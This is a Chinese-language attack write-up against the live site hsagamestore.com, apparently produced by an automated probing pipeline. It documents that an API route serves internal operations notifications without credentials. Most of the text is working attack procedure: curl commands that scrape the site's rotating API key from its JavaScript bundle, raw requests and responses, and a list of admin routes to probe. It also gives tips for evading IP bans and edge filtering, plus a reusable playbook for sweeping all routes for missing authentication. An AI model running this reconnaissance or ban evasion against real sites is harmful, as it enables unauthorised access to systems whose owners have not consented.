# hsagamestore GET /api/notifications：未纳入全站 X-API-Key 准入层

## 一句话结论

`GET /api/notifications` 完全绕过全站 `X-API-Key` 准入层：零凭据（无 key / 无 Authorization / 无 Cookie）
即 `200 / 16934B` 返回 **20 条全站后台运营通知**（字段 id / title / message / image_url / time /
pending / pinned / push_at / push_n），且与带真 key、带真 Bearer 的响应**逐字节相同**
（md5 一致、字段集无增减）⇒ 该路由既不校验 key，也不按身份过滤，全站同一份广播对所有人一致。

同批还发现 `/api/admin/get_global_alert` 零凭据可读（该路由另有独立条目，见文末关联）。
本条是「`X-API-Key` 是逐路由装饰而非全局中间件」这一结构性事实的又一个非 admin 采样点。

## 前置条件

- **IPv4 直连**：`curl -4 --noproxy '*'`（走本机/平台 mitm 代理会被改写或 TLS EOF → 假阴性）
- 必须带桌面浏览器 UA，否则 CF 边缘可能直接回 `403 / 162B` HTML
- **无需任何凭据**：不需要账号、Cookie、Authorization，也不需要前端公开的 `X-API-Key`

## 复现（五步，缺一步无法归因）

```bash
H=https://hsagamestore.com
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
```

### 步骤 0：阴性基线（排除边缘兜底 200）

```http
GET /api/zz-q7x9k2 HTTP/2
Host: hsagamestore.com
User-Agent: <UA>
```
→ `HTTP/2 404` / 22B `{"detail":"Not Found"}`

随机路径必须 404。若随机路径也是 200，说明拿到的是网关/SPA 兜底，后续结论全部作废。

### 步骤 1：主判据 —— 零凭据读全站运营通知

```http
GET /api/notifications HTTP/2
Host: hsagamestore.com
User-Agent: <UA>
（不发送任何自定义头）
```
→
```http
HTTP/2 200
content-type: application/json
content-length: 16934

{"success":true,
 "notis":[{"id":"60","title":"<运营通知标题>","message":"<正文>","image_url":"",
           "time":"05 Sep 2026, 10:12 PM","pending":"False","pinned":"True",
           "push_at":"","push_n":"0"},
          ... 共 20 条]}
```

字段语义：`pinned` / `pending` 是内部分发状态，`push_at` / `push_n` 是推送调度字段
（计划推送时间 / 已推送次数）—— 这些是运营侧内部元数据，不是给终端用户看的。

### 步骤 2：对照 —— 带真 key + 真 Bearer，响应应逐字节相同

```bash
# key 每次现取，随构建轮换，勿抄死值
JS=$(curl -sS "$H/" | grep -oE '/simg/[^"]*web2\.app\.[0-9a-f]+\.js' | head -1)
K=$(curl -sS "$H$JS" | grep -oE '[0-9a-f]{64}' | head -1)
curl -sS -4 --noproxy '*' -A "$UA" \
  -H "X-API-Key: $K" \
  -H "Authorization: Bearer <任意真非管理员 token>" \
  "$H/api/notifications" -o noti_key.json -w '[%{http_code} %{size_download}]\n'
cmp -s noti_nokey.json noti_key.json && echo IDENTICAL
```
期望 `200 / 16934 / IDENTICAL`，字段集新增=[] 丢失=[]。
⇒ key 未参与该路由鉴权，且 Bearer 身份也未参与内容过滤（全站广播本就不该按人过滤，
但连带证明**该路由根本没进准入层**）。

### 步骤 3：拒绝层基线 —— 证明全站准入层确实存在

```http
GET /api/smile/price HTTP/2
Host: hsagamestore.com
User-Agent: <UA>
（无 X-API-Key）
```
→ `HTTP/2 403` / 50B `{"detail":"Access Denied. Invalid Authorization."}`

同批 `/api/smile/stock`、`/api/user/recent_emails` 同样 `403 / 50B`（统一拒绝层）。
这一条把「全站都不校验 key」的解释排除掉，坐实属漏挂。

### 步骤 4：方法约束 —— 证明只读

```http
OPTIONS /api/notifications HTTP/2
Host: hsagamestore.com
User-Agent: <UA>
```
→ `HTTP/2 405` + `allow: GET`（POST 同）。只注册了 GET，**不存在写面**，
不要把它写成"可发通知/可推送给用户"。

### 步骤 5（可选但强烈建议）：命名空间对照

同批对 `/api/admin/*` 逐条打「不带任何头」：
- `/api/admin/ticker_history`、`/api/admin/events`、`/api/admin/order-lookup`、`/api/admin/orders/stuck`、
  `/api/admin/sancay/search`、`/api/admin/x2/balance`、`/api/admin/x2/games`、`/api/admin/broadcast_status`、
  `/api/admin/price_list`、`/api/admin/game-src`、`/api/admin/ninsrc`、`/api/admin/order-provider`、
  `/api/admin/search-suggestions`、`/api/admin/daily-claims`
  → `403 / 50B {"detail":"Access Denied. Invalid Authorization."}`
- `/api/admin/get_global_alert` → `200 / 66B {"success":true,"status":"off","message":"","show_count":"always"}`

⇒ `admin` 前缀本身不是鉴权边界，漏挂是**逐路由**的。

## 判据表

| 请求 | 期望 | 含义 |
|---|---|---|
| 随机路径（无头） | 404 / 22B | 边缘不兜底，200 可信 |
| /api/notifications 无头 | 200 / 16934B 业务 JSON | **命中：路由未挂准入层** |
| 同路径 + 真 key + 真 Bearer | 与上一步逐字节相同 | key/身份未参与判定 |
| /api/smile/price 无头 | 403 / 50B Invalid Authorization | 全站准入层存在 |
| OPTIONS /api/notifications | 405 + `Allow: GET` | 只读，无写面 |
| 随机 admin 路由无头 | 403 / 50B | 单点漏判而非命名空间开放 |

## 证伪条件（任一成立则本条不成立）

1. 无头返回 `403 {"detail":"Access Denied. Invalid Authorization."}` → 已回补准入层。
2. 随机路径也返回 200 → 200 是 WAF/网关兜底，不可信。
3. 带/不带 key 响应不同（size 或 md5 不同）→ key 参与判定，不算漏挂。
4. 200 但 body 是 HTML 或只有十几字节的伪成功信封 → 打到前置桩，换出口重测。

## 常见失败原因

- `403 / 50B`：目标已把该路由纳回全站 key 中间件 → 本条失效。
- `nginx HTML 403 / 162B` 或 TLS EOF / `000`：出口 IP 被边缘封禁，或缺浏览器 UA，换出口后重跑步骤 0 基线。
- 抄死旧 X-API-Key：key 随构建轮换，必须现场从主包 grep。
- 200 但 body 为空/`{"success":true}` 十几字节：命中前置伪成功桩。
- 用 IPv6 出口：该站对 IPv6 出口有 IP 级封禁，务必 `-4`。

## 危害边界（如实标注）

- 得到：全站运营通知正文 + 发布时间 + `pinned`/`pending` 内部分发状态 + `push_at`/`push_n` 推送调度字段。
- 未得到：uid / email / 订单码 / 兑换凭证 / 余额 / 密钥。
- 无写面（405 + `Allow: GET`），不存在"改通知/群发钓鱼"升级路径。
- 定级 **medium**：真实增量是结构性事实（middleware 逐路由装饰）再添一个采样点，
  可被后续 worker 用来判定其它未采样路由的可利用性；不含可直接变现的数据面。

## 可复用打法（同类"逐路由漏挂准入层"通用）

1. 从前端主包 grep 全部 `/api/...` 字面量，按前缀分组（admin / vpn / dlx / social / …）。
2. 每条路由发「零头」请求，记录 `code / size / body 形态 / md5`。
3. 再发「带头」（公开 API key + 任意真实会话）请求，与零头结果做 `cmp` / md5 diff。
4. 取交集：`零头 200 + body 含业务字段 + 与带头一致` → 漏挂准入层。
5. **必须配两条对照**：随机路径 404（排除兜底）、同站需鉴权路由 403（证明准入层存在）。
6. 用 `OPTIONS` 取 `Allow` 确认方法集，避免把只读漏判写成写面。
7. 优先扫「广播/状态/配置」类只读路由 —— 这类最容易被开发者当成"反正人人可看"而漏挂装饰器。

## 关联条目

- `hsagamestore-admin-get-global-alert-zerocred-route-missing-a`（id 1084）：同根因的另一处样本
  （admin 命名空间、回吐公告开关三字段、medium）。
- `hsagamestore-get-status-outside-apikey-gate-admin-status-lea`（id 28354）：同根因的非 admin 样本
  （`/api/get-status`，管理员在线状态 + 后台公告，low）。
- `hsagamestore-public-apikey-coupon-ticker-unauth`（id 808）：X-API-Key 的来源与更大匿名数据面。